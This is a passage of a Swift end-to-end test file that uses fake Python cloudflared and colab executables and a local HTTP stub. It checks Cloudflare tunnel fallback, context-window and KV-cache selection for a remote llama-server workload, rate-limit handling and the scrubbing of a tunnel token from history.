                "dev.himalaya.colab.slot::acct-cf2": tokenJSON
            ]),
            to: keyringFile,
            permissions: 0o600
        )

        // Fake cloudflared:
        // - Attempt 1 (no --protocol http2): prints trycloudflare URL + QUIC dial failure, NEVER prints Registered tunnel connection
        // - Attempt 2 (--protocol http2): prints trycloudflare URL + Registered tunnel connection
        let fakeCloudflared = binDir.appendingPathComponent("cloudflared")
        try writeExecutable(
            """
            #!\(py.path)
            import os, signal, sys, time
            signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))
            args = sys.argv[1:]
            if "--protocol" in args and "http2" in args:
                print("INF |  https://http2-fallback-ok.trycloudflare.com  |", flush=True)
                print("INF Registered tunnel connection connIndex=0 connection=cf-h2 location=sjc01 protocol=http2", flush=True)
            else:
                with open("\(attempt1PidFile.path)", "w", encoding="utf-8") as fh:
                    fh.write(str(os.getpid()))
                print("INF |  https://quic-blocked-attempt1.trycloudflare.com  |", flush=True)
                print("ERR Failed to dial a quic connection error=\\"timeout: no recent network activity\\"", flush=True)
            while True:
                time.sleep(0.1)
            """,
            at: fakeCloudflared
        )

        let fakeColab = binDir.appendingPathComponent("colab")
        try writeExecutable(
            """
            #!\(py.path)
            import os, subprocess, sys
            args = sys.argv[1:]
            if "whoami" in args:
                print("cf2-e2e@example.com")
                sys.exit(0)
            if "exec" in args:
                code = sys.stdin.read()
                res = subprocess.run([sys.executable, "-c", code], env=dict(os.environ))
                sys.exit(res.returncode)
            sys.exit(2)
            """,
            at: fakeColab
        )
        try writeProxyGuardColabShims(in: siteDir, fakeColab: fakeColab)

        let paths = AppSupportPaths(rootURL: appSupportDir)
        try paths.ensureBaseDirectories()
        let baseEnv: [String: String] = [
            "HIMALAYA_TEST_SANDBOX": "1",
            "PATH": "\(binDir.path):/usr/bin:/bin",
            "PYTHONPATH": siteDir.path,
            "FAKE_KEYRING_PATH": keyringFile.path,
            "HIMALAYA_STATE_DIR": stateDir.path,
            "HIMALAYA_CLOUDFLARE_STATE_FILE": cfStateFile.path,
            "HIMALAYA_CLOUDFLARE_PID_FILE": cfPidFile.path,
            "HIMALAYA_CLOUDFLARE_LOG_FILE": cfLogFile.path,
            "HIMALAYA_CF_ATTEMPT1_WAIT_S": "2.0",
            "HIMALAYA_CF_ATTEMPT2_WAIT_S": "10.0"
        ]
        let service = LiveComputeBackendService(
            proxyConfigProvider: { ProxyConfig(routingMode: .direct) },
            logCenter: AppLogCenter(capacity: 32),
            appSupportPaths: paths,
            homeDirectoryURL: homeDir,
            baseEnvironmentProvider: { baseEnv },
            customColabPath: fakeColab.path
        )
        let acct = try #require(try await service.adoptActiveKeyringAccount())

        let cfHandle = try await service.openCloudflareExposure(
            accountID: acct.id,
            sessionName: "sess-cf2",
            remotePort: 8007,
            exposureMinutes: ComputeGuardsConfig.sessionLifetimeCloudflareMinutes
        )
        #expect(cfHandle.publicURL.absoluteString == "https://http2-fallback-ok.trycloudflare.com", "CF-2: must NOT accept unregistered Attempt 1 QUIC URL; must fall back to --protocol http2")

        // Verify Attempt 1 PID was cleanly terminated
        let attempt1PIDStr = try String(contentsOf: attempt1PidFile, encoding: .utf8).trimmingCharacters(in: .whitespacesAndNewlines)
        let attempt1PID = try #require(Int32(attempt1PIDStr))
        #expect(kill(attempt1PID, 0) != 0, "Attempt 1 unregistered cloudflared process must be terminated before Attempt 2")

        // Verify CF_STATE_FILE records remote_port == 8007 and shuttle inspect returns it
        let cfObj = try #require(try JSONSerialization.jsonObject(with: try AtomicFileStore.readData(at: cfStateFile)) as? [String: Any])
        #expect((cfObj["remote_port"] as? NSNumber)?.intValue == 8007)

        let dev = ColabDeviceIdentity(deviceID: "dev-cf2check", deviceName: "TestMac")
        let truth = try await service.claimOrInspectRemoteShuttle(
            accountID: acct.id,
            sessionName: "sess-cf2",
            mode: .inspectOnly,
            device: dev,
            expectedEpoch: nil,
            handoffGraceSeconds: nil
        )
        #expect(truth.cloudflare?.active == true)
        #expect(truth.cloudflare?.publicURL == "https://http2-fallback-ok.trycloudflare.com")
        #expect(truth.cloudflare?.remotePort == 8007)

        // Audit F1 (CF-4): closeCloudflareExposure invoked from an ALREADY-CANCELLED Task MUST STILL kill remote cloudflared!
        let liveCFPid = try #require(truth.cloudflare?.pid.map { Int32($0) })
        #expect(kill(liveCFPid, 0) == 0, "Precondition: Attempt 2 cloudflared PID must be alive before cancelled-task close")
        let cancelledCloseTask = Task {
            // Wait until task is cancelled before invoking closeCloudflareExposure
            while !Task.isCancelled {
                try? await Task.sleep(for: .milliseconds(5))
            }
            await service.closeCloudflareExposure(accountID: acct.id, sessionName: "sess-cf2")
        }
        cancelledCloseTask.cancel()
        await cancelledCloseTask.value
        #expect(kill(liveCFPid, 0) != 0, "F1/CF-4: closeCloudflareExposure from a cancelled Task MUST still kill remote cloudflared")
        #expect(!FileManager.default.fileExists(atPath: cfStateFile.path), "F1/CF-4: CF_STATE_FILE must be removed after cancelled-task close")

        // Audit F7 (CF-2/CF-3 bridge log-fallback parity): an alive process with an UNREGISTERED URL in CF_LOG_FILE (no CF_STATE_FILE)
        // must NOT be reported as active: true during Attempt 1 QUIC blocking!
        let unregProc = Process()
        unregProc.executableURL = URL(fileURLWithPath: "/bin/sleep")
        unregProc.arguments = ["30"]
        try unregProc.run()
        defer {
            if unregProc.isRunning {
                unregProc.terminate()
                unregProc.waitUntilExit()
            }
        }
        try AtomicFileStore.writeAtomically(Data("\(unregProc.processIdentifier)\n".utf8), to: cfPidFile, permissions: 0o600)
        try AtomicFileStore.writeAtomically(
            Data("INF |  https://unregistered-quic-blocked.trycloudflare.com  |\nERR Failed to dial a quic connection\n".utf8),
            to: cfLogFile,
            permissions: 0o600
        )
        let unregTruth = try await service.claimOrInspectRemoteShuttle(
            accountID: acct.id,
            sessionName: "sess-cf2",
            mode: .inspectOnly,
            device: dev,
            expectedEpoch: nil,
            handoffGraceSeconds: nil
        )
        #expect(unregTruth.cloudflare?.active == false, "F7: shuttle inspect log-fallback must reject unregistered QUIC Attempt 1 URL without Registered tunnel connection")

        await service.shutdownLocalSubprocessesOnly()
    }

    // MARK: - 12. Real Python swapd.py Context Length, -c/-c 0/-ctk Dedup, VRAM/KV Budget & /props Fallback

    @Test("Shuttle E2E 12. swapd.py deduplicates -c/-ctk/-ctv, scales VRAM_BUDGET_GB & chooses q8_0 KV directly for 256K on 96GB G4, handles -c 0 -> model_ctx, and fixes /props top-level n_ctx + 256K fallback")
    func swapdContextLengthKVScalingAndPropsFallback() async throws {
        let dir = try makeTempDir("swapd-ctx-256k-e2e")
        defer { try? FileManager.default.removeItem(at: dir) }
        let py = try python3URL()

        var cfg256 = ComputeDraftConfig.defaultConfig(for: .llm)
        cfg256.accelerator = .g4
        cfg256.contextLength = .k256
        cfg256.extraLlamaArgs = "--temp 0.7"
        let script256 = ColabCLIRunner.buildRemoteWorkloadScript(prelude: "_himalaya_env = {}", config: cfg256, measuredVRAMGB: 96.0)
        #expect(script256.contains("REQUESTED_CONTEXT_WINDOW = 262144"))
        #expect(script256.contains("CONTEXT_WINDOW = 262144"))

        let scriptFile = dir.appendingPathComponent("swapd-256k.py")
        try AtomicFileStore.writeAtomically(Data(script256.utf8), to: scriptFile, permissions: 0o600)

        let harness = """
        import ast, http.server, io, json, os, socketserver, subprocess, sys, threading, time, urllib.request

        src = open(sys.argv[1], "r", encoding="utf-8").read()
        tree = ast.parse(src)
        compile(tree, "<swapd-256k>", "exec")

        ns = {
            "os": os, "sys": sys, "json": json, "math": __import__("math"), "re": __import__("re"),
            "subprocess": subprocess, "threading": threading, "time": time, "urllib": __import__("urllib"),
            "_EMIT_LOCK": threading.Lock(), "REQUESTED_CONTEXT_WINDOW": 262144, "CONTEXT_WINDOW": 262144,
            "VRAM_BUDGET_GB": 65.0, "SYSTEM_OVERHEAD_GB": 1.2, "WEIGHTS_OVERHEAD_RATIO": 0.03,
            "AUTO_HEADROOM_RATIO": 0.96, "_MEASURED_VRAM_GB": 96.0, "_GPU_COMPUTE_CAP": 12.0,
            "_VM_BOOT_AT_EPOCH": None, "_BILLING_STARTED_AT_EPOCH": None,
            "_MEASURED_TOK_PER_SEC": None, "_ACTUAL_CONTEXT_WINDOW": None,
            "MODEL_ALIAS": "himalaya-qwen3-27b", "DEFAULT_EXTRA_LLAMA_ARGS": ["--temp", "0.7"],
            "_himalaya_env": {},
            "_read_vm_boot_epoch": lambda ts: ts,
            "_ensure_billing_started_at_epoch": lambda ts: ts,
            "_query_gpu_compute_capability": lambda: 12.0,
            "_emit": lambda *a, **kw: None,
            "_check_proc_alive_or_fail": lambda p: None,
            "_dump_workload_log_tail": lambda: "",
            "_is_oom_failure": lambda rc, txt: False,
            "_fail": lambda code, detail="": (_ for _ in ()).throw(RuntimeError(f"{code}:{detail}")),
        }
        wanted = {"_probe_remote_vram_and_tune", "_choose_kv_fallback_order", "_build_llama_server_cmd", "_warmup_llm_inference"}
        for node in tree.body:
            if isinstance(node, ast.FunctionDef) and node.name in wanted:
                exec(compile(ast.Module(body=[node], type_ignores=[]), f"<{node.name}>", "exec"), ns, ns)

        # 1. _probe_remote_vram_and_tune on 96GB G4 with REQUESTED_CONTEXT_WINDOW=262144 -> keeps 262144 and scales kv=24.0 -> budget=65.0
        subprocess.check_output = lambda *a, **kw: "98304\\n"
        ns["_CURRENT_CANDIDATE_SPEC"] = {"recipe": "llm", "context_window": 65536}
        ns["_probe_remote_vram_and_tune"]()
        assert ns["CONTEXT_WINDOW"] == 262144, f"expected 262144, got {ns['CONTEXT_WINDOW']}"
        assert ns["_CURRENT_CANDIDATE_SPEC"]["context_window"] == 262144, f"candidate context_window must track 262144: {ns['_CURRENT_CANDIDATE_SPEC']}"
        assert round(ns["VRAM_BUDGET_GB"], 1) == 65.0, f"expected 65.0, got {ns['VRAM_BUDGET_GB']}"

        # 2. _choose_kv_fallback_order on 96GB G4 + 29 GiB 27B Q8_0 + 256 KiB/tok f16 KV @ 262144 -> straight to ["q8_0"] (no f16 OOM!)
        GIB = 1024 ** 3
        kv_order = ns["_choose_kv_fallback_order"](True, int(29 * GIB), 262144, 262144, 96.0)
        assert kv_order == ["q8_0"], f"expected direct q8_0 fallback, got {kv_order}"

        # 3. _build_llama_server_cmd deduplicates -c / --ctx-size / -ctk / -ctv
        cmd1 = ns["_build_llama_server_cmd"](
            "/bin/llama-server", "/m.gguf", 8000, "himalaya-m", 65536,
            kv_type="q8_0", extra_args=["-c", "262144", "--temp", "0.7"]
        )
        assert cmd1.count("-c") == 1 and cmd1[cmd1.index("-c") + 1] == "262144", cmd1
        assert "--ctx-size" not in cmd1 and "--temp" in cmd1, cmd1

        cmd2 = ns["_build_llama_server_cmd"](
            "/bin/llama-server", "/m.gguf", 8000, "himalaya-m", 65536,
            kv_type="q8_0", extra_args=["--ctx-size=0", "-ctk", "q4_0", "-ctv", "q4_0"]
        )
        assert cmd2.count("-c") == 1 and cmd2[cmd2.index("-c") + 1] == "0", cmd2
        assert cmd2.count("-ctk") == 1 and cmd2[cmd2.index("-ctk") + 1] == "q4_0", cmd2
        assert cmd2.count("-ctv") == 1 and cmd2[cmd2.index("-ctv") + 1] == "q4_0", cmd2

        # Audit F5: Uppercase -C (--cpu-mask) MUST NOT be misclassified as -c (--ctx-size)
        cmd3 = ns["_build_llama_server_cmd"](
            "/bin/llama-server", "/m.gguf", 8000, "himalaya-m", 262144,
            kv_type="q8_0", extra_args=["-C", "4", "--temp", "0.7"]
        )
        assert cmd3.count("-c") == 1 and cmd3[cmd3.index("-c") + 1] == "262144", cmd3
        assert "-C" in cmd3 and cmd3[cmd3.index("-C") + 1] == "4", cmd3
        ns["_himalaya_env"] = {"EXTRA_LLAMA_ARGS": ["-C", "4"]}
        ns["_probe_remote_vram_and_tune"]()
        assert ns["CONTEXT_WINDOW"] == 262144, f"-C 4 must not override CONTEXT_WINDOW, got {ns['CONTEXT_WINDOW']}"
        ns["_himalaya_env"] = {}

        # 4. _warmup_llm_inference against real 127.0.0.1:0 HTTP server:
        #    (a) /props with default_generation_settings={} and top-level n_ctx=262144 -> resolves 262144
        #    (b) /props returning 404 -> falls back to CONTEXT_WINDOW (262144), NEVER hardcoded 65536
        mode = ["top_level"]
        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a): pass
            def do_POST(self):
                _ = self.rfile.read(int(self.headers.get("Content-Length", "0")))
                body = json.dumps({"timings": {"predicted_per_second": 48.5}}).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
            def do_GET(self):
                if self.path == "/props":
                    if mode[0] == "top_level":
                        body = json.dumps({"default_generation_settings": {}, "n_ctx": 262144}).encode("utf-8")
                        self.send_response(200)
                        self.send_header("Content-Type", "application/json")
                        self.send_header("Content-Length", str(len(body)))
                        self.end_headers()
                        self.wfile.write(body)
                    elif mode[0] == "bool_dgs":
                        body = json.dumps({"default_generation_settings": {"n_ctx": True}, "n_ctx": 262144}).encode("utf-8")
                        self.send_response(200)
                        self.send_header("Content-Type", "application/json")
                        self.send_header("Content-Length", str(len(body)))
                        self.end_headers()
                        self.wfile.write(body)
                    else:
                        self.send_response(404)
                        self.end_headers()

        srv = socketserver.TCPServer(("127.0.0.1", 0), Handler)
        port = srv.server_address[1]
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        try:
            ns["CONTEXT_WINDOW"] = 65536
            ns["_ACTUAL_CONTEXT_WINDOW"] = None
            ns["_warmup_llm_inference"](object(), port, 10.0)
            assert ns["_ACTUAL_CONTEXT_WINDOW"] == 262144, f"top-level /props n_ctx failed: {ns['_ACTUAL_CONTEXT_WINDOW']}"

            mode[0] = "bool_dgs"
            ns["CONTEXT_WINDOW"] = 65536
            ns["_ACTUAL_CONTEXT_WINDOW"] = None
            ns["_warmup_llm_inference"](object(), port, 10.0)
            assert ns["_ACTUAL_CONTEXT_WINDOW"] == 262144, f"bool default_generation_settings.n_ctx must fall through to top-level n_ctx: {ns['_ACTUAL_CONTEXT_WINDOW']}"

            mode[0] = "404"
            ns["CONTEXT_WINDOW"] = 262144
            ns["_ACTUAL_CONTEXT_WINDOW"] = None
            ns["_warmup_llm_inference"](object(), port, 10.0)
            assert ns["_ACTUAL_CONTEXT_WINDOW"] == 262144, f"404 /props fallback failed: {ns['_ACTUAL_CONTEXT_WINDOW']}"
        finally:
            srv.shutdown()
            srv.server_close()

        # 5. _start_recipe resolves -c 0 -> model_ctx (131072) for KV fallback & CONTEXT_WINDOW, and skips auto KV when user sets both -ctk and -ctv
        recipe_ns = dict(ns)
        for node in tree.body:
            if isinstance(node, ast.FunctionDef) and node.name == "_start_recipe":
                exec(compile(ast.Module(body=[node], type_ignores=[]), "<_start_recipe>", "exec"), recipe_ns, recipe_ns)
        captured_cmds = []
        captured_kv_ctxs = []
        class DummyProc:
            pid = 43210
            def poll(self): return None
        orig_choose_kv = recipe_ns["_choose_kv_fallback_order"]
        def spy_choose_kv(supports_kv, total_bytes, kv_bpt_f16, cw, measured_vram):
            captured_kv_ctxs.append(cw)
            return orig_choose_kv(supports_kv, total_bytes, kv_bpt_f16, cw, measured_vram)
        recipe_ns.update({
            "concurrent": __import__("concurrent.futures"),
            "PORT": 8000, "MODEL_REPO": "org/ctx0-gguf", "QUANT_PREF": "Q8_0", "QUANT_IS_AUTO": False,
            "SELECTED_MMPROJ": None, "SELECTED_MMPROJ_SIZE": 0, "NVIDIA_LIB_DIR": "/usr/lib64-nvidia",
            "WORKLOAD_PID_FILE": os.path.join(sys.argv[2], "wl.pid"),
            "WORKLOAD_READY_FILE": os.path.join(sys.argv[2], "wl.ready"),
            "CONTEXT_WINDOW": 65536, "_MEASURED_VRAM_GB": 96.0,
            "_CURRENT_CANDIDATE_SPEC": {"recipe": "llm", "context_window": 65536},
            "_himalaya_env": {"EXTRA_LLAMA_ARGS": ["-c", "0"]},
            "_install_prebuilt_llama": lambda root, force_refresh=False: sys.argv[2],
            "_pick_gguf_files": lambda *a, **kw: (["m.gguf"], int(29 * GIB), {"m.gguf": int(29 * GIB)}),
            "_read_gguf_header": lambda *a, **kw: {"general.architecture": "llama", "llama.context_length": 131072},
            "_gguf_kv_params": lambda meta: (262144, 131072, False),
            "_compute_gguf_transfer_state": lambda *a, **kw: (int(29 * GIB), 0, False),
            "_run_dl_with_progress": lambda *a, **kw: None,
            "_verify_llama_cuda_visible": lambda *a, **kw: None,
            "_stop_old_and_prepare_start": lambda: None,
            "_check_epoch_or_cancel": lambda: None,
            "_choose_kv_fallback_order": spy_choose_kv,
            "_spawn_logged_proc": lambda cmd, env=None: (captured_cmds.append(list(cmd)), DummyProc())[1],
            "_wait_for_port_ready": lambda *a, **kw: None,
            "_verify_gpu_vram_loaded": lambda *a, **kw: None,
            "_warmup_llm_inference": lambda proc, port, timeout_s: recipe_ns.__setitem__("_ACTUAL_CONTEXT_WINDOW", recipe_ns["CONTEXT_WINDOW"]),
            "_touch_heartbeat": lambda: None,
        })
        os.environ["HIMALAYA_MODELS_DIR"] = sys.argv[2]
        os.environ["HIMALAYA_LLAMA_BIN_ROOT"] = sys.argv[2]
        fake_llama = os.path.join(sys.argv[2], "llama-server")
        open(fake_llama, "w", encoding="utf-8").write("#!/bin/sh\\necho '-ctk -ctv'\\n")
        os.chmod(fake_llama, 0o755)
        recipe_ns["_start_recipe"]()
        assert recipe_ns["CONTEXT_WINDOW"] == 131072, f"-c 0 must resolve CONTEXT_WINDOW to model_ctx=131072, got {recipe_ns['CONTEXT_WINDOW']}"
        assert recipe_ns["_CURRENT_CANDIDATE_SPEC"]["context_window"] == 131072, f"candidate context_window must track model_ctx=131072: {recipe_ns['_CURRENT_CANDIDATE_SPEC']}"
        assert captured_kv_ctxs == [131072], f"_choose_kv_fallback_order must receive model_ctx=131072, got {captured_kv_ctxs}"
        assert captured_cmds and captured_cmds[0].count("-c") == 1 and captured_cmds[0][captured_cmds[0].index("-c") + 1] == "0", captured_cmds

        # 4d. 1M context (1048576): 3-tier KV selection (f16 fits -> ["f16", "q8_0"], q8_0 fits -> ["q8_0"], q8_0 overflows -> ["q8_0", "q4_0"])
        assert ns["_choose_kv_fallback_order"](True, int(14 * GIB), 65536, 1048576, 96.0) == ["f16", "q8_0"], "1M context fitting f16 KV keeps f16"
        assert ns["_choose_kv_fallback_order"](True, int(29 * GIB), 65536, 1048576, 96.0) == ["q8_0"], "1M context overflowing f16 but fitting q8_0 KV chooses q8_0"
        assert ns["_choose_kv_fallback_order"](True, int(29 * GIB), 131072, 1048576, 96.0) == ["q8_0", "q4_0"], "1M context overflowing q8_0 KV must fall back to q4_0"

        print("SWAPD_CTX_256K_E2E_OK")
        """

        let res = await AsyncProcessRunner.run(
            executable: py,
            arguments: ["-c", harness, scriptFile.path, dir.path],
            environment: ["HIMALAYA_TEST_SANDBOX": "1", "PATH": "/usr/bin:/bin"],
            timeout: .seconds(20)
        )
        #expect(res.exitCode == 0, "stderr: \(res.stderr)\nstdout: \(res.stdout)")
        #expect(res.stdout.contains("SWAPD_CTX_256K_E2E_OK"))

        // 6. Verify LiveComputeBackendService.bootstrapWorkload detached poll returns the final ready RemoteWorkloadSnapshot?
        let binDir = dir.appendingPathComponent("bin-bs", isDirectory: true)
        let siteDir = dir.appendingPathComponent("site-bs", isDirectory: true)
        let appSupportDir = dir.appendingPathComponent("app-bs", isDirectory: true)
        let homeDir = dir.appendingPathComponent("home-bs", isDirectory: true)
        let keyringFile = dir.appendingPathComponent("keyring-bs.json")
        for u in [binDir, siteDir, appSupportDir, homeDir] {
            try FileManager.default.createDirectory(at: u, withIntermediateDirectories: true)
        }
        try installFakeKeyringModule(in: siteDir)
        let tokJSON = #"{"token":"acc-bs","refresh_token":"rt-bs","client_id":"cid"}"#
        try AtomicFileStore.writeAtomically(
            try JSONEncoder().encode([
                "google-colab-cli::oauth_token": tokJSON,
                "dev.himalaya.colab.slot::acct-bs": tokJSON
            ]),
            to: keyringFile,
            permissions: 0o600
        )
        let fakeColab = binDir.appendingPathComponent("colab")
        try writeExecutable(
            """
            #!\(py.path)
            import json, sys
            args = sys.argv[1:]
            if "whoami" in args:
                print("bs-e2e@example.com")
                sys.exit(0)
            if "exec" in args:
                code = sys.stdin.read()
                if "HIMALAYA_SWAPD_LAUNCHED:" in code:
                    print('HIMALAYA_SWAPD_LAUNCHED:{"epoch":1,"pid":9001}', flush=True)
                    sys.exit(0)
                if "HIMALAYA_WORKLOAD_STATE:" in code:
                    snap = {
                        "epoch": 1,
                        "phase": "ready",
                        "stage": "healthChecking",
                        "progress": 1.0,
                        "measured_vram_gb": 96.0,
                        "measured_tok_per_sec": 55.2,
                        "actual_context_window": 262144,
                        "serving": {
                            "recipe": "llm",
                            "alias": "himalaya-qwen3-32b",
                            "pid": 9001,
                            "port": 8000,
                            "context_window": 262144,
                            "measured_vram_gb": 96.0
                        },
                        "is_process_alive": True,
                        "is_healthy": True
                    }
                    print("HIMALAYA_WORKLOAD_STATE:" + json.dumps(snap), flush=True)
                    sys.exit(0)
            sys.exit(2)
            """,
            at: fakeColab
        )
        try writeProxyGuardColabShims(in: siteDir, fakeColab: fakeColab)
        let paths = AppSupportPaths(rootURL: appSupportDir)
        try paths.ensureBaseDirectories()
        let service = LiveComputeBackendService(
            proxyConfigProvider: { ProxyConfig(routingMode: .direct) },
            logCenter: AppLogCenter(capacity: 32),
            appSupportPaths: paths,
            homeDirectoryURL: homeDir,
            baseEnvironmentProvider: {
                [
                    "HIMALAYA_TEST_SANDBOX": "1",
                    "PATH": "\(binDir.path):/usr/bin:/bin",
                    "PYTHONPATH": siteDir.path,
                    "FAKE_KEYRING_PATH": keyringFile.path
                ]
            },
            customColabPath: fakeColab.path
        )
        let acct = try #require(try await service.adoptActiveKeyringAccount())
        let returnedSnap = try await service.bootstrapWorkload(
            accountID: acct.id,
            sessionName: "sess-bs-256k",
            config: cfg256,
            onProgress: { _ in }
        )
        #expect(returnedSnap?.phase == "ready")
        #expect(returnedSnap?.actualContextWindow == 262_144)
        #expect(returnedSnap?.measuredTokPerSec == 55.2)
        await service.shutdownLocalSubprocessesOnly()
    }

    @Test("Shuttle E2E 13. Cloudflare 429 fast-fails on attempt 1 with clean diagnostics; optional Named Tunnel Token routes by remote_port, fails cleanly on missing hostname / bad token, and scrubs token from history")
    func cloudflare429FastFailAndNamedTunnelE2E() async throws {
        let dir = try makeTempDir("cf-429-named-e2e")
        defer { try? FileManager.default.removeItem(at: dir) }

        let py = try python3URL()
        let binDir = dir.appendingPathComponent("bin", isDirectory: true)
        let siteDir = dir.appendingPathComponent("site", isDirectory: true)
        let appSupportDir = dir.appendingPathComponent("app-support", isDirectory: true)
        let homeDir = dir.appendingPathComponent("home", isDirectory: true)
        let stateDir = dir.appendingPathComponent("himalaya-state", isDirectory: true)
        let historyDir = homeDir.appendingPathComponent(".config/colab-cli/history", isDirectory: true)
        let cfStateFile = dir.appendingPathComponent("himalaya-cloudflare.json")
        let cfPidFile = dir.appendingPathComponent("himalaya-cloudflared.pid")
        let cfLogFile = dir.appendingPathComponent("himalaya-cloudflared.log")
        let modeFile = dir.appendingPathComponent("cf-mode.txt")
        let invokeLog = dir.appendingPathComponent("cf-invokes.jsonl")
        let keyringFile = dir.appendingPathComponent("keyring.json")

        for u in [binDir, siteDir, appSupportDir, homeDir, stateDir, historyDir] {
            try FileManager.default.createDirectory(at: u, withIntermediateDirectories: true)
        }
        try installFakeKeyringModule(in: siteDir)
        let tokenJSON = #"{"token":"acc-cf429","refresh_token":"rt-cf429","client_id":"cid"}"#
        try AtomicFileStore.writeAtomically(
            try JSONEncoder().encode([
                "google-colab-cli::oauth_token": tokenJSON,
                "dev.himalaya.colab.slot::acct-cf429": tokenJSON
            ]),
            to: keyringFile,
            permissions: 0o600
        )

        let fakeCloudflared = binDir.appendingPathComponent("cloudflared")
        try writeExecutable(
            """
            #!\(py.path)
            import json, os, signal, sys, time
            signal.signal(signal.SIGTERM, lambda *_: sys.exit(0))
            mode = open("\(modeFile.path)", "r", encoding="utf-8").read().strip()
            with open("\(invokeLog.path)", "a", encoding="utf-8") as fh:
                fh.write(json.dumps({
                    "args": sys.argv[1:],
                    "has_tunnel_token_env": bool(os.environ.get("TUNNEL_TOKEN")),
                    "has_cf_tunnel_token_env": bool(os.environ.get("CF_TUNNEL_TOKEN")),
                }) + "\\n")
            if mode == "quick_429":
                print("2026-12-13T02:41:45Z INF Requesting new quick Tunnel on https://api.trycloudflare.com...", flush=True)
                print("quick tunnel provisioning failed with status 429: [10000] Tunnelstore request failed", flush=True)
                sys.exit(1)
            elif mode == "named_ok":
                assert os.environ.get("TUNNEL_TOKEN"), "Expected TUNNEL_TOKEN in env"
                assert "--token" not in sys.argv[1:], "Token must never be passed on argv"
                print('INF Updated to new configuration config="{\\"ingress\\":[{\\"hostname\\":\\"comfy.my-tunnel.example\\",\\"service\\":\\"http://127.0.0.1:8188\\"},{\\"hostname\\":\\"llm.my-tunnel.example\\",\\"service\\":\\"http://127.0.0.1:8000\\"},{\\"service\\":\\"http_status:404\\"}]}"', flush=True)
                print("INF Registered tunnel connection connIndex=0 location=sjc01 protocol=quic", flush=True)
                while True: time.sleep(0.1)
            elif mode == "named_no_hostname":
                print('INF Updated to new configuration config="{\\"ingress\\":[{\\"service\\":\\"http_status:404\\"}]}"', flush=True)
                print("INF Registered tunnel connection connIndex=0 location=sjc01 protocol=quic", flush=True)
                while True: time.sleep(0.1)
            elif mode == "named_bad_token":
                tok = os.environ.get("TUNNEL_TOKEN", "")
                print(f"ERR Provided Tunnel token is not valid ({tok})", flush=True)
                sys.exit(1)
            sys.exit(2)
            """,
            at: fakeCloudflared
        )

        let fakeColab = binDir.appendingPathComponent("colab")
        try writeExecutable(
            """
            #!\(py.path)
            import json, os, subprocess, sys
            args = sys.argv[1:]
            if "whoami" in args:
                print("cf429-e2e@example.com")
                sys.exit(0)
            if "exec" in args:
                code = sys.stdin.read()
                sess = args[args.index("-s") + 1] if "-s" in args else "sess"
                hist_path = os.path.join("\(historyDir.path)", f"{sess}.jsonl")
                with open(hist_path, "a", encoding="utf-8") as hfh:
                    hfh.write(json.dumps({"code": code}) + "\\n")
                res = subprocess.run([sys.executable, "-c", code], env=dict(os.environ), capture_output=True, text=True)
                if res.stdout:
                    sys.stdout.write(res.stdout)
                    sys.stdout.flush()
                if res.stderr:
                    sys.stderr.write(res.stderr)
                if res.returncode != 0:
                    sys.stderr.write("An exception has occurred, use %tb to see the full traceback.\\nSystemExit: 1\\n")
                    sys.stderr.write("[colab] A new version of Colab CLI is available: 0.8.1 (current: 0.8.0)\\n[colab] Run 'colab update' to update.\\n")
                sys.stderr.flush()
                sys.exit(res.returncode)
            sys.exit(2)
            """,
            at: fakeColab
        )
        try writeProxyGuardColabShims(in: siteDir, fakeColab: fakeColab)

        let paths = AppSupportPaths(rootURL: appSupportDir)
        try paths.ensureBaseDirectories()
        let baseEnv: [String: String] = [
            "HIMALAYA_TEST_SANDBOX": "1",
            "PATH": "\(binDir.path):/usr/bin:/bin",
            "PYTHONPATH": siteDir.path,
            "FAKE_KEYRING_PATH": keyringFile.path,
            "HIMALAYA_STATE_DIR": stateDir.path,
            "HIMALAYA_CLOUDFLARE_STATE_FILE": cfStateFile.path,
            "HIMALAYA_CLOUDFLARE_PID_FILE": cfPidFile.path,
            "HIMALAYA_CLOUDFLARE_LOG_FILE": cfLogFile.path,
            "HIMALAYA_CF_ATTEMPT1_WAIT_S": "3.0",
            "HIMALAYA_CF_ATTEMPT2_WAIT_S": "3.0",
            "HIMALAYA_CF_NAMED_ATTEMPT1_WAIT_S": "5.0",
            "HIMALAYA_CF_NAMED_ATTEMPT2_WAIT_S": "5.0",
            "HIMALAYA_CF_NAMED_HOSTNAME_GRACE_S": "0.6"
        ]
        let service = LiveComputeBackendService(
            proxyConfigProvider: { ProxyConfig(routingMode: .direct) },
            logCenter: AppLogCenter(capacity: 64),
            appSupportPaths: paths,
            homeDirectoryURL: homeDir,
            baseEnvironmentProvider: { baseEnv },
            customColabPath: fakeColab.path
        )
        let acct = try #require(try await service.adoptActiveKeyringAccount())

        // Case 1: Quick Tunnel hits 429 Tunnelstore -> MUST fast-fail after 1 attempt ONLY and throw .cloudflareRateLimited429 with clean detail
        try "quick_429".write(to: modeFile, atomically: true, encoding: .utf8)
        do {
            _ = try await service.openCloudflareExposure(accountID: acct.id, sessionName: "sess-cf429", remotePort: 8000, exposureMinutes: 0)
            Issue.record("Expected .cloudflareRateLimited429")
        } catch let err as ComputeBackendError {
            guard case .cloudflareRateLimited429(let detail) = err else {
                Issue.record("Expected .cloudflareRateLimited429, got \(err)")
                return
            }
            let d = try #require(detail)
            #expect(d.contains("Tunnelstore request failed"))
            #expect(!d.contains("[colab]"))
            #expect(!d.contains("HIMALAYA_CF_PROGRESS:"))
        }
        let quickInvokes = try String(contentsOf: invokeLog, encoding: .utf8).split(separator: "\n")
        #expect(quickInvokes.count == 1, "Quick Tunnel 429 MUST abort after attempt 1 without hammering attempt 2 (--protocol http2), got \(quickInvokes.count) invocations")

        // Case 2: Save optional Named Tunnel Token -> runs `tunnel run` via env, matches remotePort 8000 -> https://llm.my-tunnel.example, and scrubs history
        let secretToken = "eyJ_named_e2e_super_secret_token_9911"
        _ = try await service.saveSecret(kind: .cloudflareTunnel, value: secretToken)
        try "".write(to: invokeLog, atomically: true, encoding: .utf8)
        try "named_ok".write(to: modeFile, atomically: true, encoding: .utf8)
        let namedHandle = try await service.openCloudflareExposure(accountID: acct.id, sessionName: "sess-cf429", remotePort: 8000, exposureMinutes: 0)
        #expect(namedHandle.publicURL.absoluteString == "https://llm.my-tunnel.example")

